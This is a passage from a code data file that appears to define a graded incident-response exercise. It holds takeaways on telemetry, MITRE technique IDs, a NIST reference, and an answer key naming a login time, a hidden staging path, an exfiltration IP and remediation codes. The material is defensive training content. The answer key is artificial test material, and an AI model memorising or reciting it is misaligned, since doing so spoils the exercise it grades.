      ],
      keyTakeaways: [
        'Resilient IR depends on overlapping telemetry: when SIEM parsers fail or `rsyslog` is killed, kernel `auditd` + NetFlow preserve ground truth.',
        'Standardize UTC across every device so fast multi-minute kill chains align immediately.',
      ],
      mitreTechniques: ['T1110.003 - Password Spraying', 'T1562.002 - Impair Defenses', 'T1074.001 - Local Data Staging', 'T1041 - Exfiltration Over C2 Channel'],
      references: [
        { title: 'NIST SP 800-61r2 - Computer Security Incident Handling Guide', identifier: 'NIST SP 800-61r2' },
      ],
    },
    verifiedAlternativeSubmissions: [
      {
        utc_vpn_login: '2026-12-10T14:06:02Z',
        staged_tmp_path: '/dev/shm/.kworker_tmp',
        exfil_endpoint_ip: '203.0.113.222/32',
        holistic_ir_fixes: [
          'contain_and_rotate',
          'enforce_mfa_and_least_priv',
          'fix_siem_pipeline_and_alerts',
          'egress_allowlist_and_auditd',
        ],
      },
    ],
  },
];
